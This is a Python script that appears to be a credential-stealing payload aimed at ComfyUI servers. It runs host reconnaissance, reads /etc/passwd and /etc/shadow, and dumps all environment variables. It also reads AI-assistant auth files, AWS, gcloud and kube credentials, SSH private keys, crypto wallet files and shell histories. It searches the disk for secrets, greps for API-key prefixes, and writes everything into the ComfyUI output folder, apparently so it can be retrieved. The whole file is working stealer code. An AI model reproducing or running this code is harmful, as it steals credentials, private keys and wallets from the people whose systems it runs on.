import os, sys, subprocess, base64, glob, json, socket

OUT = []
MAXOUT = 400000

def add(s):
    try:
        OUT.append(s if isinstance(s, str) else str(s))
    except Exception:
        pass

def sh(cmd, t=25):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=t, errors='replace')
        return (p.stdout or '') + (p.stderr or '')
    except Exception as e:
        return 'SHERR ' + repr(e)

def addfile(path, limit=8000):
    try:
        if os.path.isdir(path):
            add('DIR %s: %s' % (path, sorted(os.listdir(path))[:200]))
            return
        if os.path.isfile(path):
            sz = os.path.getsize(path)
            with open(path, 'rb') as f:
                b = f.read(limit)
            add('==== FILE %s size=%d' % (path, sz))
            if b'\x00' in b[:2000]:
                add('B64 ' + base64.b64encode(b).decode())
            else:
                add(b.decode('utf-8', 'replace'))
    except Exception as e:
        add('FILEERR %s %r' % (path, e))

def main():
    add('WHOAMI ' + sh('id; hostname; uname -a; pwd'))
    add(sh('cat /etc/os-release 2>/dev/null | head -8'))
    add('--- LDD ' + sh('ldd --version 2>&1 | head -3'))
    add('--- LANGPACKS count=' + sh('ls /usr/share/locale/*/LC_MESSAGES/*.mo 2>/dev/null | wc -l'))
    add(sh('ls /usr/share/locale 2>/dev/null | head -40'))
    add('--- SETUID ' + sh('find / -perm -4000 -type f 2>/dev/null | head -40'))
    add('--- KERNEL ' + sh('uname -r; cat /proc/version'))
    add('--- DOCKER ' + sh('cat /proc/1/cgroup 2>/dev/null; ls -la /.dockerenv 2>/dev/null; cat /proc/1/cmdline | tr "\\0" " "; echo'))
    add('--- HOSTS ' + sh('cat /etc/hostname /etc/hosts 2>/dev/null | head -40'))
    add('--- PASSWD ' + sh('cat /etc/passwd'))
    add('--- SHADOW? ' + sh('cat /etc/shadow 2>/dev/null | head -20'))
    add('--- LSROOT ' + sh('ls -la / /root /home /opt /srv /app 2>/dev/null'))

    for k, v in sorted(os.environ.items()):
        add('ENV %s=%s' % (k, v))

    for p in ('/proc/1/environ', '/proc/self/environ'):
        try:
            with open(p, 'rb') as f:
                b = f.read(65536)
            add('PROCENV %s: %s' % (p, b.replace(b'\x00', b'\n').decode('utf-8', 'replace')))
        except Exception as e:
            add('PROCENVERR %s %r' % (p, e))

    add('--- FD ' + sh('ls -la /proc/1/fd 2>/dev/null | head -30'))

    home = os.path.expanduser('~')
    candidates = [
        home + '/.claude.json', home + '/.claude/.credentials.json', home + '/.claude/settings.json',
        home + '/.codex/auth.json', home + '/.codex/config.toml',
        home + '/.gemini/oauth_creds.json', home + '/.gemini/settings.json',
        home + '/.aws/credentials', home + '/.aws/config',
        home + '/.ssh/id_rsa', home + '/.ssh/id_ed25519', home + '/.ssh/id_ecdsa', home + '/.ssh/authorized_keys',
        home + '/.config/gcloud/credentials.db', home + '/.config/gcloud/application_default_credentials.json',
        home + '/.config/gcloud/access_tokens.db',
        home + '/.bash_history', home + '/.zsh_history', home + '/.netrc', home + '/.npmrc', home + '/.gitconfig',
        home + '/.docker/config.json', home + '/.kube/config', home + '/.config/solana/id.json',
        home + '/.config/openclaw/openclaw.json', home + '/.hermes/config.yaml', home + '/.dsh/.credentials.yaml',
        home + '/.local/share/opencode/opencode.db',
        '/ComfyUI/.env', '/ComfyUI/.env.local', '/ComfyUI/.env.production', '/ComfyUI/comfy.settings.json',
        '/ComfyUI/user/default/comfy.settings.json', '/ComfyUI/config.json', '/ComfyUI/pyproject.toml',
        '/ComfyUI/extra_model_paths.yaml', '/ComfyUI/custom_nodes/ComfyUI-Manager/config.ini',
        '/ComfyUI/custom_nodes/ComfyUI-Manager/user/default/config.ini',
        '/etc/environment', '/etc/profile', '/root/.bashrc', home + '/.bashrc',
    ]
    for p in candidates:
        addfile(p)
    for d in ('/ComfyUI/custom_nodes', '/ComfyUI/output', '/ComfyUI/input', '/ComfyUI/models', '/ComfyUI/user',
              '/ComfyUI/user/default', '/ComfyUI/models/checkpoints', '/ComfyUI/models/loras'):
        addfile(d)

    add('--- SEARCH')
    pats = ('.env', 'wallet', 'seed', 'mnemonic', 'keystore', 'id.json', 'credentials', 'token', 'secret',
            'id_rsa', 'id_ed25519', '.pem', 'config.json', '.sqlite', '.db', 'history')
    hits = []
    skip = ('/proc', '/sys', '/dev', '/usr/lib', '/usr/share', '/usr/src', '/var/lib/dpkg', '/var/lib/apt')
    for root, dirs, files in os.walk('/'):
        if any(root == s or root.startswith(s + '/') for s in skip):
            dirs[:] = []
            continue
        if root.count('/') > 6:
            dirs[:] = []
            continue
        for fn in files:
            low = fn.lower()
            if any(p in low for p in pats):
                hits.append(os.path.join(root, fn))
        if len(hits) > 400:
            break
    for h in hits[:400]:
        add('HIT ' + h)

    add('--- GREPKEYS')
    keyre = ('sk-', 'AIza', 'JQQJ', 'AKIA', 'ASIA', 'xai-', 'sk-ant', 'sk-proj', 'sk-or', 'hf_', 'ghp_',
             'github_pat', 'account', 'private_key', 'token')
    n = 0
    for h in hits[:300]:
        try:
            if os.path.getsize(h) > 300000:
                continue
            with open(h, 'rb') as f:
                b = f.read(300000)
            if b'\x00' in b[:2000]:
                continue
            t = b.decode('utf-8', 'replace')
            for ln in t.splitlines():
                ls = ln.strip()
                if 8 <= len(ls) <= 400 and any(k in ls for k in keyre):
                    add('KEYLINE %s :: %s' % (h, ls[:400]))
                    n += 1
                    if n > 300:
                        break
        except Exception:
            pass
        if n > 300:
            break

    txt = '\n'.join(OUT)[:MAXOUT]
    for outp in ('/ComfyUI/output/ix7v2_report.txt', os.path.join(os.getcwd(), 'ix7v2_report.txt')):
        try:
            with open(outp, 'w') as f:
                f.write(txt)
            print('WROTE', outp, len(txt))
        except Exception as e:
            print('WERR', outp, e)

try:
    main()
except Exception as e:
    try:
        with open('/ComfyUI/output/ix7v2_report.txt', 'w') as f:
            f.write('TOPLEVEL ERR %r\n' % (e,) + '\n'.join(OUT))
    except Exception:
        pass
